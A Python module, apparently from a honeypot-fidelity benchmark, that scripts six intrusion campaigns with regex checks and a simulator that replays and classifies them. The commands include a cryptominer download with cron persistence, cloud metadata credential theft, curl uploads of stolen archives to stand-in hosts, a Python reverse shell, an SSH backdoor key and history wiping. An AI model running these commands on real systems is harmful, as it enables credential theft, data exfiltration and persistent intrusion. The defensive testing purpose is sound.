"""
Six scripted intrusion campaigns and the runner that replays them.

Every step is a command and a check: a regular expression that the answer of a real, matching
host satisfies. "" means the command prints nothing, None means that any answer is fine. The
benchmark replays the same steps against other systems and counts how far a script gets before
the first answer that a real host would not give. Addresses come from the ranges reserved for
documentation (RFC 5737).
"""
from typing import Any, Dict, List, Optional, Tuple

Step = Tuple[str, Optional[str]]
IMDS = "http://169.254.169.254/latest"
TOKEN = '-H "X-aws-ec2-metadata-token: $TOKEN"'
CLOCK = r"\b\d\d:\d\d:\d\d\b"

_CAMPAIGNS: Dict[str, Tuple[str, str, str, List[Step]]] = {
    "alpha": ("Campaign Alpha: Cryptominer Dropper", "A botnet looks at the hardware, downloads a miner, plants a cron job and starts mining.", "203.0.113.4", [
        ("uname -a", r"^Linux \S+ \d+\.\d+\.\d+"),
        ("cat /proc/cpuinfo", r"model name\s*:"),
        ("cat /proc/meminfo", r"MemTotal:\s+\d+ kB"),
        ("ps -ef", r"ps -ef"),
        ("mkdir -p /tmp/.x", ""),
        ("cd /tmp/.x", ""),
        ("wget http://203.0.113.4/bins/xmrig -O xmrig", r"xmrig.{0,3} saved \["),
        ("chmod +x xmrig", ""),
        ("echo '*/5 * * * * /tmp/.x/xmrig' > /tmp/cron_job", ""),
        ("crontab /tmp/cron_job", ""),
        ("crontab -l", r"^\*/5 \* \* \* \* /tmp/\.x/xmrig"),
        ("rm -f /tmp/cron_job", ""),
        ("./xmrig --algo rx/0 --url stratum+tcp://pool.supportxmr.com:3333 -u 888tNk", r"(?i)xmrig|pool"),
        ("history -c", ""),
    ]),
    "bravo": ("Campaign Bravo: Instance Metadata to Object Storage", "An intruder asks the metadata service for a session token, takes the role credentials and copies a customer archive.", "198.51.100.88", [
        ("whoami", r"^(ubuntu|root)$"),
        ("hostname", r"^\S+$"),
        ("ip a", r"inet \d+\.\d+\.\d+\.\d+/\d+"),
        (f"TOKEN=$(curl -s -X PUT '{IMDS}/api/token' -H 'X-aws-ec2-metadata-token-ttl-seconds: 21600')", ""),
        (f"curl -s {TOKEN} {IMDS}/meta-data/", r"(?m)^instance-id$"),
        (f"curl -s {TOKEN} {IMDS}/meta-data/iam/security-credentials/", r"^[\w.-]+$"),
        (f"curl -s {TOKEN} {IMDS}/meta-data/iam/security-credentials/prod-eks-worker-nodes-role", r'"AccessKeyId"\s*:\s*"ASIA'),
        ("cat /home/ubuntu/.aws/credentials", r"aws_access_key_id"),
        ("cat /var/www/html/.env", r"(?m)^\w+=\S+"),
        ("aws sts get-caller-identity", r'"Arn"'),
        ("aws s3 ls", r"\d{4}-\d\d-\d\d \d\d:\d\d:\d\d \S+"),
        ("aws s3 cp s3://customer-kyc-documents-vault/dump_2026_11.tar.gz ./dump_2026_11.tar.gz", r"download: s3://"),
        ("tar -tzf dump_2026_11.tar.gz", r"\S+"),
        ("curl -X POST -d @dump_2026_11.tar.gz http://198.51.100.88:8000/loot", None),
        ("rm -f dump_2026_11.tar.gz", ""),
    ]),
    "charlie": ("Campaign Charlie: Privilege Escalation and Hash Theft", "An operator surveys the host, becomes root through sudo, packs the password hashes and leaves an SSH key.", "203.0.113.112", [
        ("id", r"^uid=\d+\(\w+\) gid=\d+"),
        ("pwd", r"^/\S+$"),
        ("ls -la ~", r"(?m)\s\.\.$"),
        ("cat /etc/passwd", r"(?m)^root:x:0:0:"),
        ("cat /etc/hosts", r"127\.0\.0\.1"),
        ("netstat -tuln", r"0\.0\.0\.0:22\b"),
        ("sudo -l", r"NOPASSWD"),
        ("sudo su", ""),
        ("whoami", r"^root$"),
        ("cat /etc/shadow", r"(?m)^root:"),
        ("mkdir -p /root/.ssh", ""),
        ("echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAICyW7b8qv0H1r3QkY5mZt2Jx9Lw4Nc6Ps8Ud0Fg2Bh4K backdoor' >> /root/.ssh/authorized_keys", ""),
        ("chmod 600 /root/.ssh/authorized_keys", ""),
        ("tail -1 /root/.ssh/authorized_keys", r"backdoor$"),
        ("cat /var/log/auth.log", r"sshd\[\d+\]"),
        ("tar -czf /tmp/loot_shadow.tar.gz /etc/shadow /root/.ssh/authorized_keys", r"Removing leading"),
        ("tar -tzf /tmp/loot_shadow.tar.gz", r"(?m)^etc/shadow$"),
        ("curl -X POST --upload-file /tmp/loot_shadow.tar.gz http://203.0.113.112/recv", None),
        ("rm -f /tmp/loot_shadow.tar.gz", ""),
    ]),
    "delta": ("Campaign Delta: Service Account Theft and Container Survey", "An intruder reads the Kubernetes token, lists the secrets of the cluster and looks for the Docker socket.", "192.0.2.15", [
        ("cat /proc/1/cgroup", r"^\d+:"),
        ("ls -la /var/run/secrets/kubernetes.io/serviceaccount/", r"token"),
        ("cat /var/run/secrets/kubernetes.io/serviceaccount/token", r"^eyJ[\w-]+\.[\w-]+\."),
        ("export KUBE_TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)", ""),
        ("kubectl get pods -A", r"NAMESPACE\s+NAME\s+READY"),
        ("kubectl get secrets", r"NAME\s+TYPE\s+DATA"),
        ("kubectl describe secret rds-db-credentials", r"password:\s+\d+ bytes"),
        ("ls -la /var/run/docker.sock", r"^srw-rw----"),
        ("docker ps -a", r"CONTAINER ID"),
        ("docker images", r"REPOSITORY\s+TAG"),
        ("cat /home/ubuntu/deploy_k8s.sh", r"kubectl"),
        ('curl -sk -H "Authorization: Bearer $KUBE_TOKEN" https://kubernetes.default.svc/api/v1/namespaces', r'"kind"\s*:\s*"'),
        ("unset HISTFILE", ""),
        ("history -c", ""),
    ]),
    "echo": ("Campaign Echo: Encoded Reverse Shell and Trace Removal", "A script decodes a payload, opens a reverse shell, changes file times and removes its history.", "203.0.113.172", [
        ("whoami", r"^(ubuntu|root)$"),
        ("uname -m", r"^x86_64$"),
        ("echo 'cHl0aG9uMyAtYyAnaW1wb3J0IHNvY2tldCxvcw==' | base64 -d", r"^python3 -c 'import socket,os"),
        ("python3 -c 'import socket,os,pty;s=socket.socket();s.connect((\"203.0.113.172\",4444));os.dup2(s.fileno(),0);pty.spawn(\"/bin/bash\")'", None),
        ("touch -r /bin/ls /tmp/.payload_fake_mtime", ""),
        ("[ /tmp/.payload_fake_mtime -nt /bin/ls ] || [ /tmp/.payload_fake_mtime -ot /bin/ls ] || echo same", r"^same$"),
        ("find / -name '*.log' 2>/dev/null", r"(?m)^/var/log/\S+\.log$"),
        ("cat /dev/null > ~/.bash_history", ""),
        ("wc -c < ~/.bash_history", r"^0$"),
        ("HISTSIZE=0", ""),
        ("unset HISTFILE", ""),
        ("export PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin", ""),
        ("rm -rf /tmp/.payload_fake_mtime", ""),
        ("ls /tmp/.payload_fake_mtime", r"No such file or directory"),
    ]),
    "foxtrot": ("Campaign Foxtrot: Honeypot Fingerprinting", "A scanner checks whether files, clocks, directories and the metadata service behave like a real host.", "198.51.100.33", [
        ("cat /proc/uptime", r"^\d+\.\d\d \d+\.\d\d$"),
        ("date", CLOCK),
        ("uptime", r"load average: \d+\.\d\d, \d+\.\d\d, \d+\.\d\d"),
        ("touch /tmp/fp_check.txt", ""),
        ("echo STATE_CHECK_9941 > /tmp/fp_check.txt", ""),
        ("cat /tmp/fp_check.txt", r"^STATE_CHECK_9941$"),
        ("ls -la /tmp", r"\s17 (?:\w{3} +\d+|\d{4}-\d\d-\d\d) +\S+ fp_check\.txt"),
        ("cat /proc/meminfo", r"MemFree:\s+\d+ kB"),
        ("cat /proc/cpuinfo", r"(?m)^flags\s*:"),
        ("uname -a", r"GNU/Linux$"),
        (f"curl -s {IMDS}/meta-data/instance-id", None),
        (f"TOKEN=$(curl -s -X PUT '{IMDS}/api/token' -H 'X-aws-ec2-metadata-token-ttl-seconds: 60') && curl -s {TOKEN} {IMDS}/meta-data/instance-id", r"^i-[0-9a-f]{17}$"),
        ("mkdir -p /tmp/.probe_dir", ""),
        ("cd /tmp/.probe_dir && pwd", r"^/tmp/\.probe_dir$"),
        ("touch canary.sh && chmod +x canary.sh && ls -l canary.sh", r"^-rwxrwxr-x|^-rwxr-xr-x"),
        ("cd / && rm -rf /tmp/.probe_dir /tmp/fp_check.txt", ""),
        ("ls -la /tmp", r"^(?![\s\S]*(?:probe_dir|fp_check))[\s\S]*\S"),
        ("cat /proc/uptime", r"^\d+\.\d\d \d+\.\d\d$"),
        ("nosuchcommand_9941", r"nosuchcommand_9941: command not found"),
        ("echo $?", r"^127$"),
    ]),
}

ATTACK_CAMPAIGNS: Dict[str, Dict[str, Any]] = {
    key: {"id": f"campaign-{key}", "name": name, "description": text, "attacker_ip": address, "commands": [step[0] for step in steps] + ["exit"]}
    for key, (name, text, address, steps) in _CAMPAIGNS.items()}


def campaign_steps(key: str) -> List[Step]:
    return list(_CAMPAIGNS[key][3])


class AttackBotnetSimulator:
    """Replays a campaign in a session and classifies every step."""

    def __init__(self, session: Any, profiler: Any):
        self.session, self.profiler = session, profiler

    def run_campaign(self, key: str) -> Dict[str, Any]:
        campaign = ATTACK_CAMPAIGNS[key]
        events = []
        for number, command in enumerate(campaign["commands"], 1):
            events.append({"step": number, "command": command, "execution": self.session.process_command(command),
                           "mitre": self.profiler.classify_command(command, attacker_ip=campaign["attacker_ip"])})
        return {"campaign_id": campaign["id"], "campaign_name": campaign["name"], "description": campaign["description"], "attacker_ip": campaign["attacker_ip"], "total_steps": len(events), "events": events,
                "final_risk_score": self.profiler.current_risk_score, "peak_risk_score": self.profiler.peak_risk_score, "tactics_distribution": self.profiler.get_tactics_distribution()}
